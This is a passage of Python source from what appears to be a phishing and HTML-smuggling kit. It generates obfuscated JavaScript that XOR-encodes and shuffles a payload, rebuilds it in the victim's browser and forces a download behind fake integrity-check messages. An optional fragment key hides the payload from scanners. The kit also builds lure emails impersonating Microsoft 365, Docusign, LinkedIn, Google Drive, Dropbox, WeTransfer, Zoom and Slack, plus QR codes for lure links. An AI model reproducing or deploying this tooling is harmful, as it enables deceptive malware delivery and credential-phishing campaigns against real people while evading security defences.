                f'<div class="file-type-badge">{ext}</div>'
                f'<div class="file-info"><div class="fname">{fname}</div>'
                f'<div class="fmeta">{fsize}{size_text}</div></div>'
                f'</div></div>'
            )
        else:
            rows.append(
                f'<div style="display:flex;align-items:center;gap:12px;padding:10px 14px;'
                f'background:#fafafa;border:1px solid #e8e8e8;border-radius:6px;margin-bottom:10px">'
                f'<div style="width:36px;height:36px;border-radius:4px;background:#666;color:#fff;'
                f'display:flex;align-items:center;justify-content:center;font-size:10px;font-weight:700">'
                f'{ext}</div>'
                f'<div><div style="font-size:13px;font-weight:500">{fname}</div>'
                f'<div style="font-size:11px;color:#888;margin-top:2px">{fsize}</div></div></div>'
            )
    return '\n'.join(rows)


def make_smuggle_js(payload_b64, filename, fragment_key=None):
    fn = rand_var()
    v = {k: rand_var() for k in [
        'xd', 'key', 'raw', 'bytes', 'blob', 'url', 'a',
        'chunks', 'order', 'joined', 'decoded', 'i',
    ]}
    safe_fn = sanitize_filename(filename)

    if fragment_key:
        xor_key = _derive_fragment_key(fragment_key)
    else:
        xor_key = random.randint(1, 254)

    xor_data = _xor_encode(payload_b64, xor_key)
    xor_str = ','.join(str(x) for x in xor_data)
    chunk_size = _adaptive_chunk_size(len(payload_b64))
    raw_chunks = _split_csv_chunks(xor_str, chunk_size)
    num_chunks = len(raw_chunks)

    indices = list(range(num_chunks))
    shuffled = indices[:]
    random.shuffle(shuffled)

    ordered_chunks = [''] * num_chunks
    for i, si in enumerate(shuffled):
        ordered_chunks[si] = raw_chunks[i]

    chunks_js = ','.join(f'"{c}"' for c in ordered_chunks)
    order_js = ','.join(str(x) for x in shuffled)
    jw = _generate_junk_ws

    if fragment_key:
        key_block = (
            f'  var _h=location.hash.slice(1);{jw()}\n'
            f'  if(!_h){{document.body.innerHTML=\'<div style="text-align:center;padding:60px;'
            f'font-family:system-ui,sans-serif;color:#666"><h2>Link Expired</h2>'
            f'<p>This download link is no longer valid.</p></div>\';return;}}\n'
            f'  var {v["key"]}=0;for(var {v["i"]}=0;{v["i"]}<_h.length;{v["i"]}++)'
            f'{v["key"]}=({v["key"]}+_h.charCodeAt({v["i"]}))%254;{v["key"]}={v["key"]}+1;\n'
        )
    else:
        key_block = f'  var {v["key"]}={xor_key};\n'

    js = (
        f'{jw()}var {v["chunks"]}=[{chunks_js}];{jw()}\n'
        f'var {v["order"]}=[{order_js}];\n'
        f'function {fn}(){{{jw()}\n'
        f'{key_block}'
        f'  var {v["joined"]}="";{jw()}\n'
        f'  for(var {v["i"]}=0;{v["i"]}<{v["order"]}.length;{v["i"]}++){{{jw()}\n'
        f'    if({v["i"]}>0){v["joined"]}+=",";\n'
        f'    {v["joined"]}+={v["chunks"]}[{v["order"]}[{v["i"]}]];\n'
        f'  }}{jw()}\n'
        f'  var {v["xd"]}={v["joined"]}.split(",");\n'
        f'  var {v["decoded"]}="";\n'
        f'  for(var {v["i"]}=0;{v["i"]}<{v["xd"]}.length;{v["i"]}++){{\n'
        f'    {v["decoded"]}+=String.fromCharCode(parseInt({v["xd"]}[{v["i"]}])^{v["key"]});\n'
        f'  }}{jw()}\n'
        f'  var {v["raw"]}=atob({v["decoded"]});{jw()}\n'
        f'  var {v["bytes"]}=new Uint8Array({v["raw"]}.length);\n'
        f'  for(var {v["i"]}=0;{v["i"]}<{v["raw"]}.length;{v["i"]}++){v["bytes"]}[{v["i"]}]={v["raw"]}.charCodeAt({v["i"]});\n'
        f'  var {v["blob"]}=new Blob([{v["bytes"]}],{{type:"application/octet-stream"}});{jw()}\n'
        f'  var {v["url"]}=URL.createObjectURL({v["blob"]});\n'
        f'  var {v["a"]}=document.createElement("a");\n'
        f'  {v["a"]}.href={v["url"]};\n'
        f'  {v["a"]}.download="{safe_fn}";\n'
        f'  document.body.appendChild({v["a"]});{jw()}\n'
        f'  {v["a"]}.click();\n'
        f'  setTimeout(function(){{URL.revokeObjectURL({v["url"]});}},5000);\n'
        f'}}'
    )
    return fn, js


def make_trigger_js(fn_deliver, method, redirect_url=None):
    fn = rand_var()

    redirect_snippet = ''
    if redirect_url:
        safe_url = redirect_url.replace("'", "\\'")
        redirect_snippet = (
            f'\n  setTimeout(function(){{\n'
            f'    if(msg)msg.textContent="Redirecting...";\n'
            f'    setTimeout(function(){{window.location.href=\'{safe_url}\';}},800);\n'
            f'  }},1500);'
        )

    js = (
        f'function {fn}(){{\n'
        f'  var btn=document.getElementById("btn"),bar=document.getElementById("bar"),\n'
        f'      fill=document.getElementById("fill"),msg=document.getElementById("msg");\n'
        f'  if(btn){{btn.disabled=true;btn.style.opacity="0.7";}}\n'
        f'  if(bar)bar.style.display="block";\n'
        f'  if(msg)msg.style.display="block";\n'
        f'  var steps=[[300,"Preparing download..."],[900,"Verifying file integrity..."],[1500,"Decrypting..."],[2100,"Starting download..."]];\n'
        f'  steps.forEach(function(s,i){{\n'
        f'    setTimeout(function(){{\n'
        f'      if(fill)fill.style.width=((i+1)/steps.length*100)+"%";\n'
        f'      if(msg)msg.textContent=s[1];\n'
        f'    }},s[0]);\n'
        f'  }});\n'
        f'  setTimeout(function(){{\n'
        f'    if(fill)fill.style.width="100%";\n'
        f'    if(msg)msg.textContent="Download complete.";\n'
        f'    if(btn)btn.textContent="\\u2713 Downloaded";\n'
        f'    {fn_deliver}();{redirect_snippet}\n'
        f'  }},2500);\n'
        f'}}'
    )

    if method == '2':
        js += (
            f'\nwindow.onload=function(){{\n'
            f'  var btn=document.getElementById("btn");\n'
            f'  if(btn){{btn.disabled=true;btn.textContent="Preparing download...";btn.style.opacity="0.7";}}\n'
            f'  setTimeout({fn},600);\n'
            f'}};'
        )

    return fn, js


def build_html(template, payload_b64, filename, method='1',
               redirect_url=None, custom_opts=None, logo_path=None,
               dark_mode=None, display_size=None, display_files=None,
               countdown=False, fragment_key=None, env_keys=None):

    fn_deliver, smuggle_js = make_smuggle_js(payload_b64, filename, fragment_key)
    fn_trigger, trigger_js = make_trigger_js(fn_deliver, method, redirect_url)
    full_js = smuggle_js + '\n' + trigger_js

    if template == '12' and custom_opts:
        style = custom_opts
    elif template in STYLES:
        style = STYLES[template]
    else:
        style = STYLES.get('1', {})

    year = str(datetime.datetime.now().year)
    safe_filename = sanitize_filename(filename)
    html = TEMPLATE_HTML.get(template, CUSTOM_HTML)

    dark_css = ''
    if dark_mode and template != '5':
        dark_css = _gen_dark_css(template, dark_mode)

    countdown_js = ''
    if countdown and template in ('1', '4', '8', '9'):
        countdown_js = _gen_countdown_js(7)

    env_check_js = ''
    if env_keys:
        env_check_js = _gen_env_check_js(env_keys)

    extra_files_html = ''
    if display_files:
        extra_files_html = _gen_extra_files_html(display_files, template)

    filesize_prefix = f'{display_size} &middot; ' if display_size else ''
    filesize_badge = f'&middot; {display_size}' if display_size else ''
    filesize_inline = f'&middot; {display_size}' if display_size else ''
    filesize_label = display_size if display_size else 'Available after download'

    file_count = 1 + (len(display_files) if display_files else 0)
    file_count_s = 's' if file_count > 1 else ''

    replacements = {
        '__TITLE__': style.get('title', 'Download'),
        '__HEADING__': style.get('heading', 'Download Ready'),
        '__BODY__': style.get('body', 'Your file is ready.'),
        '__BTN__': style.get('btn_text', 'Download'),
        '__ACCENT__': style.get('accent', '#0078d4'),
        '__FOOTER__': style.get('footer', ''),
        '__FN__': fn_trigger,
        '__JS__': full_js,
        '__FILENAME__': safe_filename,
        '__YEAR__': year,
        '__DEADLINE__': make_deadline(),
        '__TIMESTAMP__': make_timestamp(),
        '__DECOYS__': _generate_decoy_dom(),
        '__DARK_STYLES__': dark_css,
        '__COUNTDOWN_JS__': countdown_js,
        '__ENV_CHECK__': env_check_js,
        '__EXTRA_FILES__': extra_files_html,
        '__FILESIZE__': filesize_prefix,
        '__FILESIZE_BADGE__': filesize_badge,
        '__FILESIZE_INLINE__': filesize_inline,
        '__FILESIZE_LABEL__': filesize_label,
        '__FILE_COUNT__': str(file_count),
        '__FILE_COUNT_S__': file_count_s,
    }
    for placeholder, value in replacements.items():
        html = html.replace(placeholder, value)

    if template == '2':
        html = html.replace('__ACCENT2__', style.get('accent2', '#4C00FF'))

    if template == '5':
        alert_id = ''.join(random.choices(string.digits, k=8))
        html = html.replace('__ALERTID__', alert_id)

    if template == '6':
        sender = style.get('sender_name', 'Sarah Chen')
        html = html.replace('__SENDER__', sender)
        html = html.replace('__SENDER_FIRST__', sender.split()[0])
        html = html.replace('__SENDER_TITLE__', style.get('sender_title', 'Talent Acquisition'))
        html = html.replace('__INITIALS__', style.get('sender_initials', 'SC'))

    if template in ('7', '8', '9'):
        sharer = style.get('sharer_name', 'Unknown')
        html = html.replace('__SHARER_NAME__', sharer)
        html = html.replace('__SHARER_FIRST__', sharer.split()[0])
        html = html.replace('__SHARER_EMAIL__', style.get('sharer_email', ''))
        html = html.replace('__SHARER_INITIAL__', sharer[0].upper())

    if template == '10':
        meeting_date = style.get('meeting_date', '') or make_timestamp()
        html = html.replace('__MEETING_TOPIC__', style.get('meeting_topic', 'Meeting Recording'))
        html = html.replace('__MEETING_DATE__', meeting_date)
        html = html.replace('__MEETING_DURATION__', style.get('meeting_duration', '47 min'))

    if template == '11':
        sharer = style.get('sharer_name', 'Maya Singh')
        html = html.replace('__SHARER_NAME__', sharer)
        html = html.replace('__SHARER_FIRST__', sharer.split()[0])
        html = html.replace('__SHARER_INITIAL__', sharer[0].upper())
        html = html.replace('__CHANNEL_NAME__', style.get('channel_name', '#general'))

    if template == '12':
        html = html.replace('__LOGO_TEXT__', style.get('logo_text', 'Download Portal'))

    if logo_path and os.path.isfile(logo_path):
        h = LOGO_HEIGHT.get(template, 24)
        data_uri = encode_image(logo_path)
        logo_markup = f'<img src="{data_uri}" style="height:{h}px" alt="">'
    else:
        logo_markup = DEFAULT_LOGOS.get(template, '')
    html = html.replace('__BRAND_LOGO__', logo_markup)

    return html


def build_preview(template, filename='document.pdf', **kwargs):
    dummy_b64 = base64.b64encode(b'PREVIEW_DUMMY_PAYLOAD').decode()
    return build_html(template, dummy_b64, filename, method='1', **kwargs)


def generate_email_wrapper(lure_url, template, style=None, filename='document.pdf'):
    if not style:
        style = STYLES.get(template, STYLES.get('1', {}))

    accent = style.get('accent', '#0078d4')
    title = style.get('title', 'You have a new document')
    footer = style.get('footer', '')
    year = str(datetime.datetime.now().year)
    btn_text = 'View Document'
    safe_fn = sanitize_filename(filename)

    service_line = ''
    if template in ('1', '3', '4', '5'):
        service_line = 'Microsoft 365'
    elif template == '2':
        service_line = 'Docusign'
    elif template == '6':
        service_line = 'LinkedIn'
    elif template == '7':
        service_line = 'Google Drive'
    elif template == '8':
        service_line = 'Dropbox'
    elif template == '9':
        service_line = 'WeTransfer'
        btn_text = 'Download Files'
    elif template == '10':
        service_line = 'Zoom'
        btn_text = 'View Recording'
    elif template == '11':
        service_line = 'Slack'

    return f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>{title}</title>
</head>
<body style="margin:0;padding:0;background:#f5f5f5;font-family:Arial,Helvetica,sans-serif">
<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#f5f5f5;padding:40px 20px">
<tr><td align="center">
<table role="presentation" width="520" cellpadding="0" cellspacing="0" style="background:#ffffff;border-radius:6px;overflow:hidden;box-shadow:0 1px 3px rgba(0,0,0,0.1)">
  <tr><td style="background:{accent};padding:24px 32px;text-align:center">
    <span style="color:#ffffff;font-size:18px;font-weight:600">{service_line}</span>
  </td></tr>
  <tr><td style="padding:36px 32px">
    <h1 style="margin:0 0 16px;font-size:20px;font-weight:600;color:#333">{title}</h1>
    <p style="margin:0 0 20px;font-size:14px;color:#666;line-height:1.6">
      You have a new file available for download: <strong>{safe_fn}</strong>
    </p>
    <p style="margin:0 0 28px;font-size:14px;color:#666;line-height:1.6">
      Click the button below to access your file. This link will expire in 7 days.
    </p>
    <table role="presentation" cellpadding="0" cellspacing="0"><tr><td>
      <a href="{lure_url}" target="_blank"
         style="display:inline-block;padding:12px 32px;background:{accent};color:#ffffff;
                font-size:14px;font-weight:600;text-decoration:none;border-radius:4px">
        {btn_text}
      </a>
    </td></tr></table>
    <p style="margin:28px 0 0;font-size:12px;color:#999">
      If the button doesn't work, copy and paste this link into your browser:<br>
      <a href="{lure_url}" style="color:{accent};word-break:break-all">{lure_url}</a>
    </p>
  </td></tr>
  <tr><td style="padding:20px 32px;border-top:1px solid #eee;text-align:center">
    <p style="margin:0;font-size:11px;color:#999">&copy; {year} {footer}</p>
  </td></tr>
</table>
</td></tr>
</table>
</body>
</html>'''


def generate_qr_code(url, output_path='qr.png', size=10):
    try:
        import qrcode
        qr = qrcode.QRCode(version=1, error_correction=qrcode.constants.ERROR_CORRECT_M,
                           box_size=size, border=4)
        qr.add_data(url)
        qr.make(fit=True)
        img = qr.make_image(fill_color="black", back_color="white")
        img.save(output_path)
        return output_path
    except ImportError:
        svg = _generate_qr_svg_fallback(url)
        svg_path = output_path.rsplit('.', 1)[0] + '.svg'
        with open(svg_path, 'w') as f:
            f.write(svg)
        return svg_path


def _generate_qr_svg_fallback(url):
    text = url[:80]
    encoded = base64.b64encode(text.encode()).decode()[:40]
    size = 200
    return (
        f'<svg xmlns="http://www.w3.org/2000/svg" width="{size}" height="{size + 40}" '
        f'viewBox="0 0 {size} {size + 40}">'
        f'<rect width="{size}" height="{size + 40}" fill="#fff"/>'
        f'<rect x="10" y="10" width="{size-20}" height="{size-20}" rx="8" fill="#f0f0f0" stroke="#ddd"/>'
        f'<text x="{size//2}" y="{size//2}" text-anchor="middle" dominant-baseline="middle" '
        f'font-family="monospace" font-size="11" fill="#333">QR Code</text>'
        f'<text x="{size//2}" y="{size//2+16}" text-anchor="middle" font-family="sans-serif" '
        f'font-size="9" fill="#999">pip install qrcode[pil]</text>'
        f'<text x="{size//2}" y="{size+20}" text-anchor="middle" font-family="sans-serif" '
        f'font-size="8" fill="#666">{text[:50]}{"..." if len(url) > 50 else ""}</text>'
        f'</svg>'
    )
